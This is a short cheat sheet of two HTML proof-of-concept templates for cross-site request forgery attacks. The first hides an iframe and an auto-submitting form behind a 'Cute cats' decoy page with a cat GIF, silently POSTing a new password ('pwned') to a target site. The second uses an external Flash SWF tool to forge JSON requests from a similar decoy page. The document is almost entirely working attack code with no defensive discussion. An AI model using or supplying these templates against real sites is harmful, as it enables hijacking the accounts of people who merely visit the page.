## Exploit CSRF vulnerability without redirecting the victim

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta http-equiv="X-UA-Compatible" content="ie=edge">
    <title>Cute cats</title>
</head>
<body>
    <img src="https://media.giphy.com/media/5KuPVqoVRvQcg/giphy.gif"/>
    <iframe style="display:none" name="csrf-frame"></iframe>
    <form method='POST' action='https://target.com' target="csrf-frame" id="csrf-form" style="display:none">
        <input type='hidden' name='password' value='pwned'>
        <input type='submit' value='submit'>
    </form>
    <script>document.getElementById("csrf-form").submit()</script>
</body>
</html>
```

## Exploit Flash-based CSRF vulnerability for submitting JSON formatted data

Make sure to clone https://github.com/sp1d3r/swf_json_csrf/ in root directory of your website.

```html
<!DOCTYPE html>
<html lang="en">
   <head>
      <meta charset="UTF-8">
      <meta name="viewport" content="width=device-width, initial-scale=1.0">
      <meta http-equiv="X-UA-Compatible" content="ie=edge">
      <title>Cute cats</title>
   </head>
   <body>
      <form action="https://www.example.com/test.swf">
         <input type="hidden" name="endpoint" value="http://test.com" />
         <input type="hidden" name="reqmethod" value="POST" />
         <input type="hidden" name="ct" value="application/json" />
         <input type="hidden" name="jsonData" value="{"test":"test"}" />
         <input type="hidden" name="php_url" value="https://www.example.com/test.php" />
         <input type="submit" value="Submit request" />
      </form>
   </body>
</html>
```